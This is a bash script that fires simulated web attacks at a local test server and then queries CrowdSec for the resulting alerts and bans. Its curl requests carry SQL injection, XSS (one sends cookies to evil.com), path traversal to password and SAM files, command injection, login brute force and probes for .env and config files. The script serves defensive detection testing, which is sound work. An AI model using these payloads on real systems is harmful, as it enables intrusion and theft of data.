#!/bin/bash

echo "=========================================="
echo "  🔴 REAL ATTACK SIMULATION 🔴"
echo "  Simulating multiple attackers"
echo "=========================================="
echo ""

TARGET="http://localhost"
HOST="whoami.localhost"

echo "🎯 Phase 1: RECONNAISSANCE (Port scanning)"
echo "   Attacker: 203.0.113.50"
for i in {1..5}; do
  curl -s -o /dev/null -w "%{http_code} " \
    -H "Host: $HOST" \
    -H "X-Forwarded-For: 203.0.113.50" \
    -A "Mozilla/5.0 (compatible; Nmap Scripting Engine)" \
    "$TARGET/admin"
  curl -s -o /dev/null -w "%{http_code} " \
    -H "Host: $HOST" \
    -H "X-Forwarded-For: 203.0.113.50" \
    -A "Mozilla/5.0 (compatible; Nmap Scripting Engine)" \
    "$TARGET/.env"
  sleep 0.5
done
echo ""

echo ""
echo "🎯 Phase 2: SQL INJECTION (Data exfiltration)"
echo "   Attacker: 198.51.100.75"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.75" -A "sqlmap/1.7.6#stable" 
"$TARGET/?id=1%27%20OR%20%271%27=%271"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.75" -A "sqlmap/1.7.6#stable" 
"$TARGET/?id=1%27%20UNION%20SELECT%20*%20FROM%20users--"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.75" -A "sqlmap/1.7.6#stable" 
"$TARGET/?search=admin%27%20AND%201=1--"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.75" -A "sqlmap/1.7.6#stable" 
"$TARGET/?user=%27%20OR%20%27a%27=%27a"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.75" -A "sqlmap/1.7.6#stable" 
"$TARGET/?pass=%27%20OR%20%271%27=%271%27--"
sleep 0.3
echo ""

echo ""
echo "🎯 Phase 3: XSS ATTACK (Session hijacking)"
echo "   Attacker: 192.0.2.100"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" 
"$TARGET/?search=%3Cscript%3Ealert(document.cookie)%3C/script%3E"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/?q=%3Cimg%20src=x%20onerror=alert(1)%3E"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/?input=javascript:alert(document.domain)"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/?data=%3Cbody%20onload=alert(%27hacked%27)%3E"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" 
"$TARGET/?comment=%3Cscript%3Efetch(%27http://evil.com/%27%2Bdocument.cookie)%3C/script%3E"
sleep 0.3
echo ""

echo ""
echo "🎯 Phase 4: PATH TRAVERSAL (File access)"
echo "   Attacker: 203.0.113.200"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 203.0.113.200" "$TARGET/?file=../../../etc/passwd"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 203.0.113.200" "$TARGET/?path=..%2f..%2f..%2fetc%2fshadow"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 203.0.113.200" "$TARGET/?page=..\\..\\..\\windows\\system32\\config\\sam"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 203.0.113.200" "$TARGET/?doc=../../../../../../etc/hosts"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 203.0.113.200" "$TARGET/?config=..././..././..././etc/passwd"
sleep 0.3
echo ""

echo ""
echo "🎯 Phase 5: COMMAND INJECTION (RCE attempt)"
echo "   Attacker: 198.51.100.25"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.25" "$TARGET/?cmd=;cat%20/etc/passwd"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.25" "$TARGET/?exec=`whoami`"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.25" "$TARGET/?input=$(id)"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.25" "$TARGET/?run=|ls%20-la"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 198.51.100.25" "$TARGET/?shell=;ping%20-c%201%208.8.8.8"
sleep 0.3
echo ""

echo ""
echo "🎯 Phase 6: BRUTE FORCE (Credential stuffing)"
echo "   Attacker: 203.0.113.50"
for i in {1..10}; do
  curl -s -o /dev/null -w "%{http_code} " \
    -H "Host: $HOST" \
    -H "X-Forwarded-For: 203.0.113.50" \
    -X POST \
    -d "username=admin&password=password$i" \
    "$TARGET/login"
  sleep 0.2
done
echo ""

echo ""
echo "🎯 Phase 7: SENSITIVE FILE ACCESS"
echo "   Attacker: 192.0.2.100"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/.env"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/config.php"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/.git/config"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/wp-config.php"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/database.yml"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/.htaccess"
curl -s -o /dev/null -w "%{http_code} " -H "Host: $HOST" -H "X-Forwarded-For: 192.0.2.100" "$TARGET/robots.txt"
sleep 0.2
echo ""

echo ""
echo "=========================================="
echo "  ⏳ Waiting 20 seconds for CrowdSec..."
echo "=========================================="
sleep 20

echo ""
echo "=========================================="
echo "  📊 ATTACK RESULTS"
echo "=========================================="
echo ""

echo "🔴 Detected Alerts:"
docker exec crowdsec cscli alerts list

echo ""
echo "🔴 Banned IPs:"
docker exec crowdsec cscli decisions list

echo ""
echo "=========================================="
echo "  ✅ ATTACK SIMULATION COMPLETE"
echo "=========================================="
